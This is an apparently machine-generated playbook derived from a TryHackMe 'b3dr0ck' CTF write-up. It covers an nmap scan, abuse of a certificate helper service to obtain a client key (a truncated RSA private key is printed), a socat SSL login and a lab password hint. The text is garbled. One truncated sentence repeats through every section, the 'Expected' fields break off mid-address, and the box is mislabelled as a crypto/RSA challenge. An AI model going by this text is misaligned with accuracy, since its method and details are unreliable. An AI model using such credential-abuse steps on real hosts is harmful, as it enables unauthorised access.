# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-16308EC5BE371C19`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/b3dr0ck/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/b3dr0ck/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} -oN init.nmap We know theres a simple tcp helper service listening for connections to retrieve the cert and key based on the chall description. Port 9009 has a service running.

## Concept

nmap -sC -sV {target_ip} -oN init.nmap We know theres a simple tcp helper service listening for connections to retrieve the cert and key based on the chall description. Port 9009 has a service running.

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- certutil
- certutil (command 2)
- certutil (command 3)

## Tools

nmap, netcat, socat, strings, file

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -oN init.nmap We know theres a simple tcp helper service listening for connections to retrieve the cert and key based on the chall description. Port 9009 has a service running.

```bash
# Nmap 7.92 scan initiated Sat Aug 27 14:31:12 2022 as: nmap -sC -sV -oN init.nmap {target_ip}
Nmap scan report for {target_ip}
Host is up (0.13s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 1a:c7:00:71:b6:65:f5:82:d8:24:80:72:48:ad:99:6e (RSA)
|   256 3a:b5:25:2e:ea:2b:44:58:24:55:ef:82:ce:e0:ba:eb (ECDSA)
|_  256 cf:10:02:8e:96:d3:24:ad:ae:7d:d1:5a:0d:c4:86:ac (ED25519)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to https://{target_ip}:4040/
|_http-server-header: nginx/1.18.0 (Ubuntu)
9009/tcp open  pichat?
| fingerprint-strings:
|   NULL:
|     ____ _____
|     \x20\x20 / / | | | | /\x20 | _ \x20/ ____|
|     \x20\x20 /\x20 / /__| | ___ ___ _ __ ___ ___ | |_ ___ / \x20 | |_) | |
|     \x20/ / / _ \x20|/ __/ _ \| '_ ` _ \x20/ _ \x20| __/ _ \x20 / /\x20\x20| _ <| |
|     \x20 /\x20 / __/ | (_| (_) | | | | | | __/ | || (_) | / ____ \| |_) | |____
|     ___|_|______/|_| |_| |_|___| _____/ /_/ _____/ _____|
|_    What are you looking for?
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port9009-TCP:V=7.92%I=7%D=8/27%Time=630A62F9%P=x86_64-pc-linux-gnu%r(NU
SF:LL,29E,"\n\n\x20__\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20__\x20\x20_\x
SF:20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20_\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20____\x20\x20\x20_____\x20\
SF:n\x20\\\x20\\\x20\x20\x20\x20\x20\x20\x20\x20/\x20/\x20\|\x20\|\x20\x20
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\|\x20\|\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20\x20/\\\x20\x20\x20\|\x20\x20_\x20\\\x20/\x20____\|\n\x20\x20\\\x
SF:20\\\x20\x20/\\\x20\x20/\x20/__\|\x20\|\x20___\x20___\x20\x20_\x20__\x2
SF:0___\x20\x20\x20___\x20\x20\|\x20\|_\x20___\x20\x20\x20\x20\x20\x20/\x2
SF:0\x20\\\x20\x20\|\x20\|_\)\x20\|\x20\|\x20\x20\x20\x20\x20\n\x20\x20\x2
SF:0\\\x20\\/\x20\x20\\/\x20/\x20_\x20\\\x20\|/\x20__/\x20_\x20\\\|\x20'_\
SF:x20`\x20_\x20\\\x20/\x20_\x20\\\x20\|\x20__/\x20_\x20\\\x20\x20\x20\x20
SF:/\x20/\\\x20\\\x20\|\x20\x20_\x20<\|\x20\|\x20\x20\x20\x20\x20\n\x20\x2
SF:0\x20\x20\\\x20\x20/\\\x20\x20/\x20\x20__/\x20\|\x20\(_\|\x20\(_\)\x20\
SF:|\x20\|\x20\|\x20\|\x20\|\x20\|\x20\x20__/\x20\|\x20\|\|\x20\(_\)\x20\|
SF:\x20\x20/\x20____\x20\\\|\x20\|_\)\x20\|\x20\|____\x20\n\x20\x20\x20\x2
SF:0\x20\\/\x20\x20\\/\x20\\___\|_\|\\___\\___/\|_\|\x20\|_\|\x20\|_\|\\__
SF:_\|\x20\x20\\__\\___/\x20\x20/_/\x20\x20\x20\x20\\_\\____/\x20\\_____\|
SF:\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x
```

### analysis: certutil

certutil gives us the following usage: We can type certutil fred fred and get the information we need: Now we can do the same thing as before to get the password: <REDACTED_SECRET> stdio ssl:{target_ip}:54321,cert=fred.cert,key=fred.key,verify=0

Documented artifact:
Cert Tool Usage:
----------------

Show current certs:
  certutil ls

Generate new keypair:
  certutil [username] [fullname]

**Expected:** gives us the following usage: We can type certutil fred fred and get the information we need: Now we can do the same thing as before to get the password: <REDACTED_SECRET> stdio ssl:10.

### analysis: certutil (command 2)

certutil gives us the following usage: We can type certutil fred fred and get the information we need: Now we can do the same thing as before to get the password: <REDACTED_SECRET> stdio ssl:{target_ip}:54321,cert=fred.cert,key=fred.key,verify=0

Documented artifact:
Generated: clientKey for fred: /usr/share/abc/certs/fred.clientKey.pem
Generated: certificate for fred: /usr/share/abc/certs/fred.certificate.pem
-----BEGIN RSA PRIVATE KEY-----
MIIEpQIBAAKCAQEA1+rIWuBCgbpHkBZzt+mqq+nT5aPtuBSmIK9ZsXoH/syHWbCy
n4l8B02LrK/AURD4T+6hXsJ4lRrvYB+6doDH7X9wwoOrRelz4+In7bzJeU+ymGhI
jiRQskJxtWL4+otIGyzwOrqg69FMNGDMA9+ejPlW2cuTXs0M/It3z4VZJipL0oLC
vRHW83ysut9KQ6dkUVEVcMS6p+28aeFO5R4xOqq5ALwq+QufQx97+2uSdfBoYDai
iQFJrritOwJ1RPTwQRO73EZKidHBJKSvRn8keqNg5vLvlRGTvCxAXYnGVVO8mH/v
w+w/7uV1nFGRMDNHSXKsKda/OtUIM4yhmnVDEQIDAQABAoIBAQDQ75b1qXFyC4pY
egF8hJbtSJYN7/WHXiPsGQLYZNf7zntjZUNUcjwc7QMuFdwqFhvTbX2mLtV0o93j
zJApQDE3N00sTTGds2y7pgsxWLA1vdN6+97J/YZBGV7jQWThPYqHEZNdoV87EwuE
2+5QCUJp9JYAp6hx4kag020a2VUNQbVikNGMqdUhZHCzjOZ6pcTncbjC1UErOYn8
PxdqoDoOtB7LbTKk0OHWWAtBAvJ9UnzozSwt9Q/QIu5U3ntnBN5NihnrCivcnisn
TTOG84uoxbK5hQRTG3/+yEsjh3Oonu69s/yRXZbOX+IF3hZvMW2RQrFuzhLmaB6l
S0HcByHJAoGBAPK1CNwZwj+hHi0Z3LkYUu/JYfV6vHT+RX1iUjun6WN9cGVb1WAp
4rOr6tbBSMQF3v+IR1idHidED7Ks3qBANyXxfVD9FSKhZxP20FcZWGPwCybGQA7m
ovkoklnZCJYOdZT8giyxPXfv+uyx4z56lJqDWFpE1wlbKVgSWmXrPa9TAoGBAOO+
INe0RpDbqttHRo2eaEscBbKB65yJ8STv5kDWwYt4A4KgDKgBMVaVK++SKN0MsDiG
5siSmSqt0eB0ZgyXAaJKEE/m6vx2LX8+UF99goUrDnCoo9Z

**Expected:** gives us the following usage: We can type certutil fred fred and get the information we need: Now we can do the same thing as before to get the password: <REDACTED_SECRET> stdio ssl:10.

### analysis: certutil (command 3)

certutil gives us the following usage: We can type certutil fred fred and get the information we need: Now we can do the same thing as before to get the password: <REDACTED_SECRET> stdio ssl:{target_ip}:54321,cert=fred.cert,key=fred.key,verify=0

```bash
Welcome: 'fred' is authorized.
b3dr0ck> help
Password hint: YabbaDabbaD0000! (user = 'fred')
```

**Expected:** gives us the following usage: We can type certutil fred fred and get the information we need: Now we can do the same thing as before to get the password: <REDACTED_SECRET> stdio ssl:10.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/b3dr0ck/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/b3dr0ck/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
